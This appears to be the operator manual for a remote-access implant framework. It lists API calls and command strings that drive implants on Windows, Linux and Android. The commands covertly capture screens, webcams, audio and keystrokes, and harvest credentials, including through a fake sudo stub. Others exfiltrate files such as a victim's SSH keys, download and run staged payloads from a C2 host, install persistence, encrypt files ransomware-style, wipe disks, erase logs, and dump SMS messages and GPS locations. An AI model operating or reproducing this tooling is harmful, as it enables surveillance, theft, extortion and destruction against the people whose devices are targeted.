# Command Reference

Every command that can be queued for an implant — either through the Sessions UI or the API — follows the same wire format:

```
cmd
cmd:arg
```

A command with no argument is just the command name. A command with an argument is `cmd:arg` where the part after the first colon is the argument string. When the argument itself contains colons (e.g. file paths, sub-command args), only the first colon is the separator — the rest is passed as-is to the module.

---

## Sending commands via the API

```http
POST /api/sessions/{session_id}/command
Content-Type: application/json
Authorization: Bearer <your_token>

{
  "cmd": "screenshot",
  "arg": "continuous:10"
}
```

For commands with no argument, omit the `arg` field or set it to `""`.

To add a command directly to the queue without waiting for the next API response cycle:

```http
POST /api/sessions/{session_id}/queue
Content-Type: application/json

{
  "cmd": "audio",
  "arg": "30"
}
```

To read the current queue:

```http
GET /api/sessions/{session_id}/queue
→ { "queue": ["audio:30", "recon", "screenshot"] }
```

To remove one item (by index):

```http
DELETE /api/sessions/{session_id}/queue/{index}
```

To clear all queued commands:

```http
DELETE /api/sessions/{session_id}/queue
```

---

## Screenshot

**Module:** Screenshot | **Platform:** Windows, Linux

| Command string | Effect |
|---------------|--------|
| `screenshot` | Take one screenshot immediately |
| `screenshot:continuous:N` | Start continuous capture every N seconds (e.g. `screenshot:continuous:10`) |
| `screenshot:stop` | Stop continuous capture |

**Notes:**
- Results appear in **Loot → Screenshots**
- If N is omitted from the continuous form, the implant uses its compile-time default interval
- Sending `screenshot` while continuous mode is active forces an immediate capture but does not stop the loop

---

## Webcam

**Module:** Webcam | **Platform:** Windows (DirectShow), Linux (V4L2), Android

| Command string | Platform | Effect |
|---------------|----------|--------|
| `webcam` | Win, Linux, Android | Capture one frame from the default/first camera |
| `webcam:front` | Android only | Capture one frame from the front-facing camera |
| `webcam:back` | Android only | Capture one frame from the rear camera |
| `webcam:continuous:N` | Win, Linux, Android | Start continuous capture every N seconds |
| `webcam:stop` | Win, Linux, Android | Stop continuous capture |

**Notes:**
- Results appear in **Loot → Screenshots** (same gallery as screenshots)
- `front` and `back` are only meaningful on Android — on Windows and Linux, any unrecognized arg (including `front`/`back`) falls through to a plain single capture, same as sending `webcam` with no arg

---

## Audio

**Module:** Audio | **Platform:** Windows (WASAPI), Linux (ALSA/PulseAudio), Android

| Command string | Effect |
|---------------|--------|
| `audio:N` | Record a single N-second audio clip (e.g. `audio:60`) |
| `audio` | Record using the compile-time default duration |
| `audio:continuous:N` | Start continuous recording — capture a clip every N seconds indefinitely |
| `audio:continuous` | Continuous with compile-time default duration per clip |
| `audio:stop` | Stop continuous recording |

**Notes:**
- Results appear in **Loot → Audio**
- N is in seconds
- In continuous mode, the implant records → uploads → records again with no gap

---

## Keylogger

**Module:** Keylogger | **Platform:** Windows (SetWindowsHookEx), Linux (evdev), Android (Accessibility Service)

| Command string | Effect |
|---------------|--------|
| `keylogger` | Start the keylogger |
| `keylogger:stop` | Stop the keylogger and flush buffered keys |

**Notes:**
- Results appear in **Loot → Keylog**
- On Windows and Linux, the keylogger runs as a background thread — it captures all keystrokes globally, not just for one application
- On Android, the Accessibility Service must be enabled by the user first (see the Android guide)

---

## Clipboard

**Module:** Clipboard | **Platform:** Windows, Linux, Android

| Command string | Effect |
|---------------|--------|
| `clipboard` | Dump the current clipboard contents once |

**Notes:**
- Results appear in **Loot → Clipboard**
- If the clipboard contains an image, it is uploaded as a screenshot-type file

---

## Recon

**Module:** Recon | **Platform:** Windows, Linux, Android

| Command string | Effect |
|---------------|--------|
| `recon` | Run a full system survey and upload the result |

**Notes:**
- Results appear in **Loot → Recon**
- Collected data includes: hostname, OS version, username, uptime, running processes, network interfaces, installed software (Windows), environment variables, and open ports
- No arguments — always runs the full survey

---

## Shell

**Module:** Shell | **Platform:** Windows, Linux, Android

| Command string | Effect |
|---------------|--------|
| `shell:<command>` | Execute a shell command and return output |

**Example:**

```
shell:whoami
shell:ipconfig /all
shell:cat /etc/passwd
```

**Notes:**
- On Windows the command runs inside `cmd.exe`; prefix with `powershell -c "..."` to use PowerShell
- On Linux/Android the command runs via `/bin/sh -c`
- Output is returned as a result on the next check-in
- Long-running commands block the check-in loop — use background execution (`cmd &` on Linux, `start /b cmd` on Windows) for anything that takes more than a few seconds

---

## File Exfil

**Module:** File Exfil | **Platform:** Windows, Linux, Android

| Command string | Effect |
|---------------|--------|
| `file_exfil` | Run the full file sweep using the configured search paths and file type filters |
| `file_exfil_path:<path>` | Exfil a specific file or directory immediately |

**Examples:**

```
file_exfil_path:C:\Users\victim\Documents\passwords.xlsx
file_exfil_path:/home/user/.ssh/id_rsa
file_exfil_path:C:\Users\victim\Desktop
```

**Notes:**
- Results appear in **Loot → Files**
- `file_exfil` respects the search paths and file type filters set at build time
- `file_exfil_path` bypasses filters and sends whatever is at that path (file or directory tree)
- Directory targets are scanned recursively

---

## Download & Execute

**Module:** Download & Execute | **Platform:** Windows, Linux

| Command string | Effect |
|---------------|--------|
| `download_exec:<url>` | Download a file from the URL and execute it |

**Example:**

```
download_exec:https://example.com/update.exe
download_exec:https://stage.yourc2.net/payload
```

**Notes:**
- On Windows: downloads to a temp path and spawns a new process
- On Linux: downloads into memory or an anonymous `memfd`, executes without writing to disk when possible
- Stage your payload first via **Build → Builds → STAGE** to get the URL

---

## Credentials

**Module:** Credentials | **Platform:** Windows, Linux

| Command string | Effect |
|---------------|--------|
| `credentials` | Harvest credentials from the system |

**Notes:**
- On Windows: reads Windows Credential Manager, browser saved passwords, common config files
- On Linux: reads browser profiles, SSH keys, git credentials, shell history, common credential files
- Results appear in **Loot → Credentials**
- No arguments

---

## Persistence

**Module:** Persistence | **Platform:** Windows, Linux

| Command string | Effect |
|---------------|--------|
| `persistence` | Install persistence using all configured methods |

**Notes:**
- Persistence methods are configured at build time (registry run key, scheduled task, startup folder, service, WMI subscription, etc.)
- Triggering `persistence` re-installs using whatever methods were selected at build time
- No runtime method selection — to change methods, rebuild the implant

---

## Selfdestruct

**Module:** Selfdestruct | **Platform:** Windows, Linux, Android

| Command string | Effect |
|---------------|--------|
| `selfdestruct` | Clean up traces and terminate the implant |

**Notes:**
- Removes persistence entries, cleans up temp files, deletes the implant binary, then exits
- On Windows: also attempts to clear relevant event log entries
- Once sent, the session goes dark — it will not check in again
- Use this at end-of-operation, not as a kill switch during active work

---

## Wiper

**Module:** Wiper | **Platform:** Windows, Linux

| Command string | Effect |
|---------------|--------|
| `wiper` | Wipe the filesystem recursively from the drive root |

**Notes:**
- This is destructive and irreversible — it overwrites and deletes files starting from the filesystem root
- Use only when instructed by the operation plan
- The UI requires checkbox confirmation before sending this command

---

## Netscan

**Module:** Netscan | **Platform:** Linux only

| Command string | Effect |
|---------------|--------|
| `netscan:passive` | Passively collect ARP table and route entries without sending probes |
| `netscan:arp` | Send ARP requests across local subnets and collect responding hosts |
| `netscan:ping:<cidr>` | ICMP ping sweep of a CIDR range (e.g. `netscan:ping:192.168.1.0/24`) |
| `netscan:tcp:<cidr>` | TCP port scan of a CIDR range using default port list |
| `netscan:tcp:<cidr>:<ports>` | TCP scan with a specific port list (e.g. `netscan:tcp:10.0.0.0/24:22,80,443,3389`) |
| `netscan:banner:<ip>:<port>` | Grab the banner from a single host and port (e.g. `netscan:banner:10.0.0.5:22`) |
| `netscan:status` | Report current timeout and max-host settings |

**Notes:**
- Results appear in **Loot** (NS tag)
- Scanning generates network traffic — use `passive` first if stealth is a priority
- Default port list when using `netscan:tcp:<cidr>` without a port spec: 21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 3306, 3389, 5432, 5900, 8080, 8443

---

## Remote Desktop

**Module:** Remote Desktop | **Platform:** Windows

The remote desktop module is normally controlled through the Sessions panel UI. For queue or API use, the wire commands are:

| Command string | Effect |
|---------------|--------|
| `remote_desktop:start` | Start the screen stream (uses default frame interval) |
| `remote_desktop:start:N` | Start stream with N ms between frames |
| `remote_desktop:stop` | Stop the stream |
| `remote_desktop:rdp` | Enable Windows RDP (opens firewall, enables service) |
| `remote_desktop:refresh` | Force a full frame refresh |
| `remote_desktop:record` | Start recording frames to disk on the C2 side |
| `remote_desktop:record:N` | Record with N ms between frames |
| `remote_desktop:record_stop` | Stop recording |
| `remote_desktop:monitors` | List available monitors |
| `remote_desktop:monitor:N` | Switch stream to monitor index N (0-based) |
| `remote_desktop:monitor:all` | Stream all monitors combined |
| `remote_desktop:click:X:Y:btn` | Mouse click at (X, Y) with button `left`/`right`/`middle` |
| `remote_desktop:dblclick:X:Y` | Double-click at (X, Y) |
| `remote_desktop:press:X:Y:btn` | Mouse button down at (X, Y) |
| `remote_desktop:mouseup:X:Y:btn` | Mouse button up at (X, Y) |
| `remote_desktop:move:X:Y` | Move cursor to (X, Y) |
| `remote_desktop:scroll:X:Y:delta` | Scroll at (X, Y) by delta (positive = up) |
| `remote_desktop:key:vk:down` | Send virtual key code VK with down=1 (press) or down=0 (release) |
| `remote_desktop:type:text` | Type a string as keystrokes |
| `remote_desktop:clip:get` | Get the remote clipboard |
| `remote_desktop:clip:set:text` | Set the remote clipboard to text |
| `remote_desktop:input:reset` | Reset input state (release all held keys) |

**Notes:**
- X/Y coordinates are floating-point fractions (0.0–1.0) of screen dimensions, not pixel values
- Use the live RDP panel in Sessions for interactive work — queue these commands only for scripted or scheduled operations

---

## Elevate (UAC Bypass)

**Platform:** Windows only

| Command string | Effect |
|---------------|--------|
| `elevate` | Attempt to re-launch the implant with elevated privileges via UAC prompt |

**Notes:**
- Opens a UAC dialog on the target — only works if the target has an account with admin rights
- If successful, a new elevated session appears in the session list and the old one exits
- If the target dismisses the prompt or lacks admin rights, nothing happens (no feedback)

---

## Patch (Hot-patch config)

| Command string | Effect |
|---------------|--------|
| `patch:<params>` | Update the implant's live config without rebuilding |

**Param format** (space-separated key=value pairs):

```
patch:sleep=30000 jitter=20 host=newgate.example.com port=443
```

| Key | Value |
|-----|-------|
| `sleep` | Sleep interval in milliseconds |
| `jitter` | Jitter percentage (0–100) |
| `host` | New C2 hostname or IP |
| `port` | New C2 port |
| `kill_date` | Unix timestamp — implant exits after this time |

**Notes:**
- Changes take effect on the next check-in cycle
- Use `patch:sleep=300000 jitter=50` to drop an active session to a low-and-slow profile
- Use `patch:host=new-gate.com port=443` to migrate a session to a new Gate without losing it

---

## Encrypt

**Module:** Encrypt | **Platform:** Windows, Linux

| Command string | Effect |
|---------------|--------|
| `encrypt:<key_hex>\|<path>` | Encrypt files at path using a hex key |

**Example:**

```
encrypt:deadbeefdeadbeef1234567890abcdef|C:\Users\victim\Documents
```

**Notes:**
- Key is a hex-encoded encryption key
- Path can be a file or directory (directory is encrypted recursively)
- This module is for targeted ransomware-style operations — handle with care

---

## Anti-Forensics

**Module:** Anti-Forensics | **Platform:** Linux

| Command string | Effect |
|---------------|--------|
| `antiforensics` | Run trace cleanup: clear login records, bash history, auth logs |

**Notes:**
- No arguments
- Clears `/var/log/wtmp`, `/var/log/btmp`, `/var/log/auth.log`, `.bash_history`, and similar
- Run at end-of-operation before selfdestruct

---

## Fake Sudo

**Module:** Fake Sudo | **Platform:** Linux

| Command string | Effect |
|---------------|--------|
| `fakesudo` | Replace `sudo` in the shell with a credential-harvesting stub |

**Notes:**
- When the user types `sudo` in their shell, the stub captures the password and exfils it
- Removes itself after one capture
- Results appear in **Loot → Credentials**

---

## Toast (Notification)

**Module:** Toast | **Platform:** Windows

| Command string | Effect |
|---------------|--------|
| `toast:<message>` | Display a Windows notification popup with the given text |

**Example:**

```
toast:Your system update is complete.
```

**Notes:**
- Appears as a standard Windows notification in the notification tray
- Use for social engineering prompts (e.g. credential harvesting pretexts)

---

## SMS Dump

**Module:** SMS | **Platform:** Android only

| Command string | Effect |
|---------------|--------|
| `sms` | Dump all SMS messages from the device |

**Notes:**
- Results appear in **Loot → Files** (SMS tag)
- Requires `READ_SMS` permission granted at install time

---

## Location

**Module:** Location | **Platform:** Android only

| Command string | Effect |
|---------------|--------|
| `location` | Get the device's current GPS location |

**Notes:**
- Results appear in **Loot**
- Accuracy depends on whether GPS is enabled and whether the app has Background Location permission
- A single trigger returns the best location fix available at that moment

---

## Summary table

| Command | Module required | Windows | Linux | Android |
|---------|----------------|---------|-------|---------|
| `screenshot` | Screenshot | ✓ | ✓ | — |
| `screenshot:continuous:N` | Screenshot | ✓ | ✓ | — |
| `screenshot:stop` | Screenshot | ✓ | ✓ | — |
| `webcam` | Webcam | ✓ | ✓ | ✓ |
| `webcam:front` | Webcam | — | — | ✓ |
| `webcam:back` | Webcam | — | — | ✓ |
| `webcam:continuous:N` | Webcam | ✓ | ✓ | ✓ |
| `webcam:stop` | Webcam | ✓ | ✓ | ✓ |
| `audio:N` | Audio | ✓ | ✓ | ✓ |
| `audio:continuous:N` | Audio | ✓ | ✓ | ✓ |
| `audio:stop` | Audio | ✓ | ✓ | ✓ |
| `keylogger` | Keylogger | ✓ | ✓ | ✓ |
| `keylogger:stop` | Keylogger | ✓ | ✓ | ✓ |
| `clipboard` | Clipboard | ✓ | ✓ | ✓ |
| `recon` | Recon | ✓ | ✓ | ✓ |
| `shell:<cmd>` | Shell | ✓ | ✓ | ✓ |
| `file_exfil` | File Exfil | ✓ | ✓ | ✓ |
| `file_exfil_path:<path>` | File Exfil | ✓ | ✓ | ✓ |
| `download_exec:<url>` | Download & Execute | ✓ | ✓ | — |
| `credentials` | Credentials | ✓ | ✓ | — |
| `persistence` | Persistence | ✓ | ✓ | — |
| `selfdestruct` | Selfdestruct | ✓ | ✓ | ✓ |
| `wiper` | Wiper | ✓ | ✓ | — |
| `netscan:<sub>` | Netscan | — | ✓ | — |
| `remote_desktop:<sub>` | Remote Desktop | ✓ | — | — |
| `elevate` | — (built-in) | ✓ | — | — |
| `patch:<params>` | — (built-in) | ✓ | ✓ | ✓ |
| `encrypt:<key>\|<path>` | Encrypt | ✓ | ✓ | — |
| `antiforensics` | Anti-Forensics | — | ✓ | — |
| `fakesudo` | Fake Sudo | — | ✓ | — |
| `toast:<msg>` | Toast | ✓ | — | — |
| `sms` | SMS | — | — | ✓ |
| `location` | Location | — | — | ✓ |
